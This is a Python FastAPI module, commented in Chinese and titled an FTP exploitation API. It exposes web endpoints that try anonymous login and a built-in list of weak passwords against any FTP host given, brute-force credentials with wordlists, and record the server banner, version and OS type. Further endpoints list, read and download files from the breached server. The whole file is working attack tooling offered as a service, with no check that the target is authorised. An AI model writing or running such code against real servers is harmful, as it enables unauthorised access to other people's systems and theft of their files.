"""
FTP漏洞利用API
"""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List
from ftplib import FTP
import socket

router = APIRouter(prefix="/api/ftp", tags=["ftp"])


class FTPExploitRequest(BaseModel):
    host: str
    port: int = 21
    username: Optional[str] = None
    password: Optional[str] = None
    timeout: int = 10


class FTPBruteForceRequest(BaseModel):
    host: str
    port: int = 21
    usernames: Optional[List[str]] = None
    passwords: Optional[List[str]] = None
    timeout: int = 10


@router.post("/exploit")
async def exploit_ftp(request: FTPExploitRequest):
    """
    利用FTP弱密码漏洞
    """
    try:
        # 如果提供了凭据，直接尝试
        if request.username:
            result = try_ftp_login(
                request.host, 
                request.port, 
                request.username, 
                request.password or '', 
                request.timeout
            )
            if result['success']:
                return result
        
        # 尝试匿名登录
        result = try_ftp_login(request.host, request.port, 'anonymous', '', request.timeout)
        if result['success']:
            result['credentials']['note'] = '匿名登录'
            return result
        
        # 尝试常见弱密码
        users = ['admin', 'ftp', 'root', 'user']
        passwords = ['', 'admin', '123456', 'password', 'ftp', '12345']
        
        for user in users:
            for pwd in passwords:
                result = try_ftp_login(request.host, request.port, user, pwd, request.timeout)
                if result['success']:
                    return result
        
        return {
            "success": False,
            "message": "所有尝试均失败，未找到有效凭据"
        }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


@router.post("/brute-force")
async def brute_force_ftp(request: FTPBruteForceRequest):
    """
    暴力破解FTP
    """
    try:
        usernames = request.usernames or ['admin', 'ftp', 'root', 'user', 'anonymous']
        passwords = request.passwords or ['', 'admin', '123456', 'password', 'ftp', '12345', 'root']
        
        for username in usernames:
            for password in passwords:
                result = try_ftp_login(request.host, request.port, username, password, request.timeout)
                if result['success']:
                    return {
                        "success": True,
                        "credentials": result['credentials'],
                        "files": result.get('files', []),
                        "message": f"成功破解! 用户名: {username}, 密码: {password or '(空)'}"
                    }
        
        return {
            "success": False,
            "message": "暴力破解失败，未找到有效凭据"
        }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


def try_ftp_login(host: str, port: int, username: str, password: str, timeout: int = 10):
    """
    尝试FTP登录
    """
    try:
        ftp = FTP(timeout=timeout)
        ftp.connect(host, port)
        
        # 获取FTP banner（包含版本信息）
        welcome_msg = ftp.getwelcome()
        
        # 提取版本信息
        version = extract_ftp_version(welcome_msg) if welcome_msg else None
        
        ftp.login(username, password)
        
        # 获取系统类型（SYST命令）
        os_type = None
        try:
            syst_response = ftp.sendcmd('SYST')
            # 响应格式: "215 UNIX Type: L8"
            os_type = syst_response.replace('215 ', '').strip()
        except:
            pass
        
        # 登录成功，获取文件列表
        files = []
        try:
            files = ftp.nlst()
        except:
            pass
        
        # 获取当前目录
        pwd = '/'
        try:
            pwd = ftp.pwd()
        except:
            pass
        
        ftp.quit()
        
        result = {
            "success": True,
            "host": host,
            "port": port,
            "credentials": {
                "username": username,
                "password": password or "(空)"
            },
            "files": files[:20],  # 最多返回20个文件
            "current_dir": pwd,
            "message": f"FTP登录成功! 发现 {len(files)} 个文件"
        }
        
        # 添加版本信息
        if version:
            result["version"] = version
            result["banner"] = welcome_msg
        
        # 添加系统类型
        if os_type:
            result["os_type"] = os_type
        
        return result
        
    except socket.timeout:
        return {"success": False, "error": "连接超时"}
    except Exception as e:
        return {"success": False, "error": str(e)}


def extract_ftp_version(banner: str) -> str:
    """从FTP banner中提取版本信息"""
    import re
    
    if not banner:
        return None
    
    # 常见FTP服务器版本模式
    patterns = [
        (r'vsFTPd\s+(\d+\.\d+\.\d+)', 'vsftpd'),
        (r'vsftpd\s+(\d+\.\d+\.\d+)', 'vsftpd'),
        (r'ProFTPD\s+(\d+\.\d+\.\d+)', 'ProFTPD'),
        (r'FileZilla\s+Server\s+(\d+\.\d+\.\d+)', 'FileZilla Server'),
        (r'Microsoft\s+FTP\s+Service.*Version\s+(\d+\.\d+)', 'Microsoft FTP'),
        (r'Pure-FTPd.*(\d+\.\d+\.\d+)', 'Pure-FTPd'),
        (r'(\d+\.\d+\.\d+)', None),  # 通用版本号
    ]
    
    for pattern, name in patterns:
        match = re.search(pattern, banner, re.IGNORECASE)
        if match:
            version_num = match.group(1)
            if name:
                return f"{name} {version_num}"
            else:
                return version_num
    
    return None


def register_ftp_routes(app):
    """注册FTP API路由"""
    app.include_router(router)
    print("✅ [STARTUP] FTP漏洞利用API注册成功")



class FTPListRequest(BaseModel):
    host: str
    port: int = 21
    username: str
    password: str
    path: str = "/"
    timeout: int = 10


@router.post("/list")
async def list_ftp_directory(request: FTPListRequest):
    """
    列出FTP目录内容
    """
    try:
        ftp = FTP(timeout=request.timeout)
        ftp.connect(request.host, request.port)
        ftp.login(request.username, request.password)
        
        # 切换到指定目录
        try:
            ftp.cwd(request.path)
        except:
            pass
        
        # 获取文件列表
        files = []
        try:
            # 尝试使用MLSD (更详细的列表)
            for name, facts in ftp.mlsd():
                if name in ['.', '..']:
                    continue
                files.append({
                    'name': name,
                    'type': facts.get('type', 'file'),
                    'size': int(facts.get('size', 0)) if facts.get('size') else None
                })
        except:
            # 回退到NLST
            for name in ftp.nlst():
                if name in ['.', '..']:
                    continue
                # 尝试判断是否是目录
                is_dir = False
                try:
                    ftp.cwd(name)
                    is_dir = True
                    ftp.cwd('..')
                except:
                    pass
                
                files.append({
                    'name': name,
                    'type': 'dir' if is_dir else 'file',
                    'size': None
                })
        
        ftp.quit()
        
        return {
            "success": True,
            "path": request.path,
            "files": files
        }
        
    except Exception as e:
        return {
            "success": False,
            "error": str(e)
        }


class FTPDownloadRequest(BaseModel):
    host: str
    port: int = 21
    username: str
    password: str
    path: str
    filename: str
    timeout: int = 10


@router.post("/download")
async def download_ftp_file(request: FTPDownloadRequest):
    """
    下载FTP文件
    """
    try:
        from io import BytesIO
        import base64
        
        ftp = FTP(timeout=request.timeout)
        ftp.connect(request.host, request.port)
        ftp.login(request.username, request.password)
        
        # 切换到指定目录
        try:
            ftp.cwd(request.path)
        except:
            pass
        
        # 下载文件到内存
        file_data = BytesIO()
        try:
            ftp.retrbinary(f'RETR {request.filename}', file_data.write)
        except Exception as e:
            ftp.quit()
            return {
                "success": False,
                "error": f"下载失败: {str(e)}"
            }
        
        ftp.quit()
        
        # 转换为base64
        file_data.seek(0)
        content = file_data.read()
        content_base64 = base64.b64encode(content).decode('utf-8')
        
        return {
            "success": True,
            "filename": request.filename,
            "size": len(content),
            "content": content_base64,
            "message": f"文件下载成功: {request.filename} ({len(content)} 字节)"
        }
        
    except Exception as e:
        return {
            "success": False,
            "error": str(e)
        }


class FTPReadRequest(BaseModel):
    host: str
    port: int = 21
    username: str
    password: str
    path: str
    filename: str
    timeout: int = 10


@router.post("/read")
async def read_ftp_file(request: FTPReadRequest):
    """
    读取FTP文件内容（文本文件）
    """
    try:
        from io import BytesIO
        
        ftp = FTP(timeout=request.timeout)
        ftp.connect(request.host, request.port)
        ftp.login(request.username, request.password)
        
        # 切换到指定目录
        try:
            ftp.cwd(request.path)
        except:
            pass
        
        # 下载文件到内存
        file_data = BytesIO()
        try:
            ftp.retrbinary(f'RETR {request.filename}', file_data.write)
        except Exception as e:
            ftp.quit()
            return {
                "success": False,
                "error": f"读取失败: {str(e)}"
            }
        
        ftp.quit()
        
        # 尝试解码为文本
        file_data.seek(0)
        content = file_data.read()
        
        # 尝试多种编码
        text_content = None
        for encoding in ['utf-8', 'gbk', 'gb2312', 'latin-1']:
            try:
                text_content = content.decode(encoding)
                break
            except:
                continue
        
        if text_content is None:
            return {
                "success": False,
                "error": "无法解码文件内容，可能是二进制文件"
            }
        
        return {
            "success": True,
            "filename": request.filename,
            "size": len(content),
            "content": text_content,
            "message": f"文件读取成功: {request.filename}"
        }
        
    except Exception as e:
        return {
            "success": False,
            "error": str(e)
        }
